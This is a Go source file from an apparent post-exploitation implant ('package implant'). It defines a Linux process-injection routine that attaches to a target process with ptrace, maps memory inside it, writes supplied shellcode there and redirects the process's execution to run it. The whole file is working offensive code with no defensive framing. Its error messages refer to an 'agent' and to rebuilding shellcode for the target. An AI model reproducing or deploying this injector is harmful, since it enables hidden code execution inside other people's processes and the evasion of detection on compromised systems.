//go:build linux
// +build linux

package implant











import (
	"fmt"
	"os"
	"runtime"
	"syscall"
)

func rinjectInject(pid int, sc []byte) (string, error) {

	if exe, err := os.Readlink(fmt.Sprintf("/proc/%d/exe", pid)); err == nil {
		if arch := targetArchOfPath(exe); arch != "" && arch != runtime.GOARCH {
			return "", fmt.Errorf(
				"rinject: target arch %q does not match agent arch %q; rebuild the shellcode for the target",
				arch, runtime.GOARCH)
		}
	}


	if err := syscall.PtraceAttach(pid); err != nil {
		return "", fmt.Errorf(
			"rinject: PTRACE_ATTACH: %w (same-uid target or root; check kernel.yama.ptrace_scope)", err)
	}
	defer syscall.PtraceDetach(pid)

	var ws syscall.WaitStatus
	if _, err := syscall.Wait4(pid, &ws, 0, nil); err != nil {
		return "", fmt.Errorf("rinject: wait for stop: %w", err)
	}


	var regs syscall.PtraceRegs
	if err := syscall.PtraceGetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rinject: get regs: %w", err)
	}
	origPC := getPCRegArch(&regs)


	mapSize := (uintptr(len(sc)) + 0xFFF) &^ 0xFFF
	remoteAddr, err := remoteMmap(pid, mapSize)
	if err != nil {
		return "", fmt.Errorf("rinject: remote mmap: %w", err)
	}

	if n, werr := processVmWritev(pid, remoteAddr, sc); werr != nil || n != len(sc) {

		word := make([]byte, 8)
		for off := 0; off < len(sc); off += 8 {
			for i := range word {
				word[i] = 0
			}
			end := off + 8
			if end > len(sc) {
				end = len(sc)
			}
			copy(word, sc[off:end])
			if _, perr := syscall.PtracePokeData(pid, remoteAddr+uintptr(off), word); perr != nil {
				return "", fmt.Errorf("rinject: write at +%d: %w", off, perr)
			}
		}
	}


	if err := prepareReturnArch(pid, &regs, origPC); err != nil {
		return "", fmt.Errorf("rinject: continuation: %w", err)
	}
	setPCRegArch(&regs, uint64(remoteAddr))
	if err := syscall.PtraceSetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rinject: set regs: %w", err)
	}


	if err := syscall.PtraceDetach(pid); err != nil {
		return "", fmt.Errorf("rinject: detach: %w", err)
	}
	return "", nil
}
